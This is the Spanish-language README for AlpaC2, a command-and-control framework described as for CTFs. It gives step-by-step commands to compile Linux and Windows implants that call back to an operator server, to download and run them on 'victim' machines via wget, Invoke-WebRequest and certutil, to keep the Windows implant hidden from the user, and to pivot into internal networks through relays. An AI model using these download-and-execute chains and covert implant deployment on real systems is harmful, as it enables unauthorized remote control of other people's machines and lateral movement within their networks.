# AlpaC2 — CTF Command & Control Framework

## Componentes

```
Servidor C2 (Ubuntu)          Víctima Linux
┌──────────────────┐          ┌──────────────────────┐
│  FastAPI server  │◄─────────│  implant_linux_amd64 │
│  SQLite DB       │  HTTP    │  (binario ~5MB)      │
│  Dashboard UI    │          │  sin deps            │
└──────────────────┘          └──────────────────────┘
        │ WebSocket                    
  Navegador (tú)               Víctima Windows
                               ┌──────────────────────┐
                               │  implant.exe         │
                               │  (~5MB, sin consola) │
                               │  sin deps            │
                               └──────────────────────┘
```

---

## Estado actual — Componentes verificados

| Componente | Estado | Notas |
|-----------|--------|-------|
| Servidor C2 (FastAPI + SQLite) | ✅ Funciona | Ubuntu, puerto 8080 |
| Dashboard (WebSocket live) | ✅ Funciona | Navegador → `http://IP:8080` |
| Implant Linux (binario estático) | ✅ Funciona | `implant_linux_amd64`, sin deps |
| Implant Windows (.exe, sin consola) | ✅ Funciona | `implant_windows_amd64.exe`, sin deps |
| Pivote / relay (TCP forwarder) | ✅ Funciona | Botón `⚡ Start Relay` en dashboard |
| Build implant desde dashboard | ✅ Funciona | Botón `🔨 BUILD` → compila en servidor → wget desde víctima |
| Delete de sesiones | ✅ Funciona | Botón × en cada sesión |
| Vista de topología (mapa) | ✅ Funciona | Botón ⬡ TOPOLOGY en topbar |
| **Múltiples shells por sesión** | ✅ Funciona | Barra de tabs `[shell-1][shell-2][+]` — cada tab independiente |
| **CWD persistente** (`cd` persiste) | ✅ Funciona | El implant trackea directorio actual — mostrado en badge del tab |
| **Servidor local desde pivot** | ✅ Funciona | Botón `📡 Deploy` → descarga implant a /tmp + `python3 http.server` |
| **Advertencia SSH interactivo** | ✅ Funciona | Detecta `ssh ` y muestra aviso sobre bloqueo |

---

## Cheat Sheet — Comandos exactos

### Servidor Ubuntu (C2)
```bash
# Instalar deps (una sola vez)
sudo apt update && sudo apt install -y python3 python3-pip python3-venv golang-go
cd /opt/alpac2 && python3 -m venv venv && source venv/bin/activate
pip install -r server/requirements.txt

# Arrancar C2
cd /opt/alpac2 && source venv/bin/activate
uvicorn server.main:app --host 0.0.0.0 --port 8080

# Servir binarios a víctimas
cd /opt/alpac2/dist && python3 -m http.server 9090
```

### Compilar implants (desde Ubuntu, reemplaza IP)

Define `C2_KEY` en tu entorno local con la misma API key de `config.json`; los scripts ya no incluyen una clave predeterminada.
```bash
# Linux
cd /opt/alpac2/implants/linux
C2_URL=http://TU_IP:8080 C2_KEY="$C2_KEY" bash build.sh

# Windows
cd /opt/alpac2/implants/windows
C2_URL=http://TU_IP:8080 C2_KEY="$C2_KEY" bash build.sh
```

### Víctima Linux
```bash
wget http://TU_IP:9090/implant_linux_amd64 -O /tmp/implant
chmod +x /tmp/implant && /tmp/implant
```

### Víctima Windows
```powershell
# PowerShell
Invoke-WebRequest http://TU_IP:9090/implant_windows_amd64.exe -OutFile C:\Users\Public\implant.exe
Start-Process C:\Users\Public\implant.exe
```
```cmd
# CMD
certutil -urlcache -f http://TU_IP:9090/implant_windows_amd64.exe C:\Users\Public\implant.exe
C:\Users\Public\implant.exe
```

---

## PASO 1 — Configurar `config.json`

Copia la plantilla y edita tu configuración local **una sola vez**:

```bash
cp config.example.json config.json
```

`config.json` está excluido de Git. No subas tu IP real ni tus credenciales. Genera una API key y una contraseña propias; los valores siguientes son marcadores:

```json
{
  "public_ip": "203.0.113.42",
  "port": 8080,
  "api_key": "CHANGE_THIS_API_KEY",
  "admin_password": "CHANGE_THIS_PASSWORD"
}
```

| Campo | Descripción |
|-------|-------------|
| `public_ip` | IP pública del servidor Ubuntu (`curl -s ifconfig.me`) |
| `port` | Puerto del servidor C2 (default 8080) |
| `api_key` | Clave bakeada en los implants al compilar |
| `admin_password` | Contraseña del dashboard — protege `/api/config` y el acceso al panel |

> **`admin_password` ≠ `api_key`** — son independientes. Los implants usan `api_key`. El operador usa `admin_password` para entrar al dashboard.

Con esto configurado, el dashboard pre-rellena automáticamente el modal de build con la URL correcta. No hay que escribir la IP en ningún otro lugar.

---

## PASO 2 — Preparar el servidor Ubuntu

### 2a. Copiar el proyecto al servidor

Desde tu máquina local, sube la carpeta del proyecto al servidor Ubuntu:

```bash
# Opción A — SCP (desde tu máquina local)
scp -r /ruta/local/alpac2 usuario@203.0.113.42:/opt/alpac2

# Opción B — rsync (más rápido si el servidor ya tiene archivos)
rsync -av /ruta/local/alpac2/ usuario@203.0.113.42:/opt/alpac2/
```

Conéctate al servidor:
```bash
ssh usuario@203.0.113.42
cd /opt/alpac2
```

### 2b. Instalar Python y dependencias del servidor C2

```bash
sudo apt update
sudo apt install -y python3 python3-pip python3-venv

# Crear entorno virtual
python3 -m venv venv
source venv/bin/activate

# Instalar dependencias
pip install -r server/requirements.txt

# Verificar
python3 -c "import fastapi, uvicorn; print('OK')"
```

### 2c. Instalar Go (para compilar el implant)

```bash
sudo apt install -y golang-go
go version
# Necesitas >= go1.21
```

> Si `apt` instala una versión vieja (< 1.21), instala la última manualmente:
> ```bash
> wget https://go.dev/dl/go1.22.3.linux-amd64.tar.gz
> sudo rm -rf /usr/local/go
> sudo tar -C /usr/local -xzf go1.22.3.linux-amd64.tar.gz
> echo 'export PATH=$PATH:/usr/local/go/bin' >> ~/.bashrc
> source ~/.bashrc
> go version   # debe mostrar go1.22.3
> ```

---

## PASO 3 — Compilar el implant Linux

```bash
cd alpac2/implants/linux

# Compilar con tu IP pública bakeada dentro del binario
C2_URL=http://203.0.113.42:8080 C2_KEY="$C2_KEY" bash build.sh

# El script produce:
#   ../../dist/implant_linux_amd64   ← para x86_64 (la mayoría de sistemas)
#   ../../dist/implant_linux_arm64   ← para ARM (Raspberry Pi, etc.)
```

La API key es obligatoria y se pasa por `C2_KEY`:
```bash
C2_URL=http://203.0.113.42:8080 C2_KEY="$C2_KEY" bash build.sh
```

> **¿Cuándo recompilar?**
> Cada vez que cambie tu IP pública o la API key. El binario lleva la URL dentro.

---

## PASO 3b — Compilar el implant Windows (.exe) ✅

El `.exe` se compila desde Ubuntu — no necesitas Windows ni mingw.
Go hace cross-compile nativo con `CGO_ENABLED=0`.

```bash
cd /opt/alpac2/implants/windows

# Compilar con tu IP pública bakeada
C2_URL=http://203.0.113.42:8080 C2_KEY="$C2_KEY" bash build.sh

# Produce:
#   ../../dist/implant_windows_amd64.exe   ← Windows 64-bit (la mayoría)
#   ../../dist/implant_windows_386.exe     ← Windows 32-bit
```

Con API key personalizada:
```bash
C2_URL=http://203.0.113.42:8080 C2_KEY="$C2_KEY" bash build.sh
```

> El `.exe` usa `-H windowsgui` → **no aparece ninguna ventana de consola** al ejecutarse.
> El implant corre en background invisible para el usuario.

---

## PASO 3c — Ejecutar el implant en la víctima Windows ✅

Transfiere el `.exe` a la víctima Windows por cualquier medio (HTTP, SMB, etc.):

```bash
# Desde Ubuntu, servir el binario:
cd /opt/alpac2/dist
python3 -m http.server 9090
```

En la víctima Windows, descarga y ejecuta:
```powershell
# PowerShell (víctima Windows):
Invoke-WebRequest http://203.0.113.42:9090/implant_windows_amd64.exe -OutFile C:\Users\Public\implant.exe
Start-Process C:\Users\Public\implant.exe
```

O desde cmd:
```cmd
certutil -urlcache -f http://203.0.113.42:9090/implant_windows_amd64.exe C:\Users\Public\implant.exe
C:\Users\Public\implant.exe
```

El implant:
- No abre ventana de consola
- Se registra en el C2 y aparece en el dashboard en segundos
- Ejecuta comandos vía `cmd.exe /C`
- **No requiere ninguna instalación en la víctima**

---

## PASO 4 — Levantar el servidor C2

### 4a. Abrir el puerto en el firewall

```bash
sudo ufw allow 8080/tcp
sudo ufw status   # verificar que aparece 8080
```

### 4b. Arrancar el servidor

Desde `/opt/alpac2` en el servidor Ubuntu:

```bash
cd /opt/alpac2
source venv/bin/activate

uvicorn server.main:app --host 0.0.0.0 --port 8080
```

Verás en consola algo como:
```
INFO:     Started server process [12345]
INFO:     Uvicorn running on http://0.0.0.0:8080
INFO:     C2 server started
```

Verificar que responde (desde el mismo servidor):
```bash
curl http://localhost:8080/api/stats
# → {"total_sessions":0,"online_sessions":0,"pending_tasks":0}
```

**Dashboard** (abre en tu navegador): `http://203.0.113.42:8080`  
**API docs / Swagger**: `http://203.0.113.42:8080/docs`

---

### 4c. Correr el servidor en background (para CTF / sesión larga)

**Opción 1 — tmux** (recomendado, puedes volver a conectarte):
```bash
# Instalar tmux si no está
sudo apt install -y tmux

# Crear sesión
tmux new -s alpac2

# Dentro del tmux: arrancar servidor
cd /opt/alpac2
source venv/bin/activate
uvicorn server.main:app --host 0.0.0.0 --port 8080

# Desconectarse sin matar el proceso: Ctrl+B, luego D
# Volver a la sesión más tarde:
tmux attach -t alpac2
```

**Opción 2 — nohup** (más simple, logs a archivo):
```bash
cd /opt/alpac2
source venv/bin/activate
nohup uvicorn server.main:app --host 0.0.0.0 --port 8080 > alpac2.log 2>&1 &

echo "PID: $!"          # guarda este PID para matar el proceso después
tail -f alpac2.log       # ver logs en tiempo real
```

**Parar el servidor:**
```bash
# Si usas nohup, mata por PID:
kill <PID>

# O busca el proceso:
pkill -f "uvicorn server.main"
```

---

## PASO 5 — Ejecutar el implant en la víctima Linux

Copia el binario a la máquina víctima (por cualquier medio: scp, wget, netcat, etc.):

```bash
# Desde el servidor C2, subir al target:
scp dist/implant_linux_amd64 usuario@IP_VICTIMA:/tmp/

# En la máquina víctima:
chmod +x /tmp/implant_linux_amd64
/tmp/implant_linux_amd64
```

El implant:
1. Se registra automáticamente en el C2
2. Aparece en el dashboard en segundos
3. Envía heartbeat cada 30s
4. Consulta tareas pendientes cada 5s

**No necesita Python, Go, ni nada instalado en la víctima.** El binario es autocontenido.

---

## Pivote — Acceder a redes internas

### Escenario
```
Internet         Red interna
C2 Ubuntu ←── Machine A (pivot) ←── Machine B (sin internet)
```
Machine B no puede llegar al C2, pero sí puede llegar a Machine A.

### Paso a paso

**1. Activar relay en Machine A** (ya comprometida, implant corriendo):

Desde el dashboard, selecciona la sesión de Machine A y envía:
```
__relay__:9090
```
El implant abre el puerto 9090 en Machine A y redirige todo el tráfico al C2.
El dashboard muestra: `⚡ Relay active on :9090 → http://C2_IP:8080`

**2. Compilar implant para Machine B desde el dashboard:**

Click en `🔨 BUILD` en el topbar:
- OS: Linux (o Windows)
- Arch: amd64
- C2 URL: `http://MACHINE_A_INTERNAL_IP:9090` ← IP interna del pivot, no la del C2
  - Si el relay está activo, aparece automáticamente como opción "Quick fill"
- Click `BUILD →` (compila en el servidor Ubuntu, ~5-10s)
- El dashboard muestra el comando wget listo para copiar

**3. Ejecutar en Machine B** — envía el comando wget a la sesión de Machine A:
```bash
# El dashboard genera esto automáticamente, solo copia y pega:
wget http://C2_IP:8080/files/implant_linux_amd64 -O /tmp/implant && chmod +x /tmp/implant && /tmp/implant
```
> El binario `implant_linux_amd64` ahora apunta a Machine A:9090, no al C2 directamente.

**4. Machine B aparece en el dashboard.** Para marcarla como pivotada:
- Selecciona la sesión de Machine B
- Click en `↪ Set Pivot` → selecciona Machine A como relay
- El mapa de topología (`⬡ TOPOLOGY`) muestra la jerarquía visualmente

---

## Flujo operacional

```
1. Tú (dashboard) → envías comando "id"
2. AlpaC2 crea tarea con status: pending
3. Implant (cada 5s) consulta tareas pendientes
4. Implant ejecuta "id", reporta resultado
5. Dashboard muestra output en tiempo real (WebSocket)
```

**Si el implant se desconecta:** las tareas pendientes persisten en SQLite.
Al reconectar, el implant las recoge y ejecuta automáticamente.

---

## Resumen de archivos

```
alpac2/
├── server/               Servidor C2 (FastAPI + SQLite)
│   ├── main.py           App, WebSocket, watchdog de heartbeat
│   ├── database.py       SQLite (tablas sessions + tasks)
│   ├── models.py         Modelos de request
│   ├── ws_manager.py     Broadcast WebSocket al dashboard
│   └── routes/
│       ├── sessions.py   Register, heartbeat, comandos, historial
│       └── tasks.py      Resultados de tareas, estado
├── implants/
│   ├── linux/
│   │   ├── implant.go    Implant Go → binario estático Linux
│   │   ├── go.mod
│   │   └── build.sh      Cross-compile desde Ubuntu → amd64 + arm64
│   └── windows/
│       ├── implant.go    Implant Go → .exe Windows (sin ventana)
│       ├── go.mod
│       └── build.sh      Cross-compile desde Ubuntu → amd64 + 386
├── dashboard/
│   └── index.html        UI (Vanilla JS + WebSocket, archivo único)
├── dist/                 Binarios compilados (generado por build.sh)
│   ├── implant_linux_amd64
│   ├── implant_linux_arm64
│   ├── implant_windows_amd64.exe
│   └── implant_windows_386.exe
└── scripts/
    ├── setup.sh          Instala dependencias Python
    └── start.sh          Levanta uvicorn
```

---

## API Reference

| Método | Ruta | Descripción |
|--------|------|-------------|
| GET    | `/api/sessions` | Lista sesiones |
| POST   | `/api/sessions/register` | El implant se registra |
| POST   | `/api/sessions/{id}/heartbeat` | Keep-alive del implant |
| GET    | `/api/sessions/{id}/tasks` | Implant consulta tareas pendientes |
| POST   | `/api/sessions/{id}/command` | Operador envía comando |
| GET    | `/api/sessions/{id}/history` | Historial de tareas |
| POST   | `/api/tasks/result` | Implant reporta resultado |
| POST   | `/api/tasks/{id}/start` | Marca tarea en progreso |
| GET    | `/api/stats` | Contadores globales |
| WS     | `/ws` | Dashboard tiempo real |

---

## Funcionalidades avanzadas — Sprint 4

### Múltiples shells por sesión (tabs)
Cada sesión tiene una barra de tabs en el terminal. El operador puede abrir tantos shells paralelos como necesite:
- `[shell-1] [shell-2] [+]` — botón `+` para nueva terminal, `×` para cerrarla
- Cada tab tiene su propio historial de comandos (↑↓)
- Cada tab mantiene su propio directorio de trabajo

### CWD persistente — `cd` recuerda el path
El problema: cada comando se ejecuta en un subprocess nuevo, `cd /tmp` no afecta al siguiente.

**Solución:** el implant envuelve cada comando en `cd <cwd> && { cmd; }; printf CWD_ACTUAL`. El servidor trackea el CWD en `tab_states`. La siguiente tarea ya parte desde el directorio correcto. El tab badge muestra el CWD actual en tiempo real.

### Serve implant desde pivot (máquinas sin internet)
Escenario: Machine B no tiene acceso al C2, pero sí puede llegar a Machine A (pivot).

Botón `📡 Deploy` en la sesión del pivot:
1. Selecciona qué binario servir + puerto HTTP
2. Click "Enviar a sesión" → envía automáticamente:
   ```bash
   wget http://C2_IP:8080/files/implant_linux_amd64 -O /tmp/implant_srv && chmod +x /tmp/implant_srv
   cd /tmp && nohup python3 -m http.server 8888 2>/dev/null &
   ```
3. El modal muestra el comando listo para ejecutar en Machine B:
   ```bash
   wget http://PIVOT_IP:8888/implant_srv -O /tmp/implant && chmod +x /tmp/implant && /tmp/implant
   ```

### SSH interactivo — advertencia automática
Cuando el operador escribe `ssh user@host`, el dashboard detecta el patrón y muestra:
> ⚠ Comando SSH interactivo detectado. Puede bloquearse. → Usa `ssh -N -f -L` para tunnels background, o ⚡ Relay.

El comando se envía igual — el operador decide si proceder.

---

## Sprints

- [x] Sprint 1 — Servidor + implant Linux (binario estático) + Dashboard
- [x] Sprint 2 — Implant Windows (.exe, sin consola, cross-compile desde Ubuntu)
- [x] Sprint 3 — Pivote/relay, delete sesiones, mapa de topología
- [x] Sprint 4 — Múltiples tabs, CWD persistente, deploy desde pivot, ANSI stripping, SSH warning
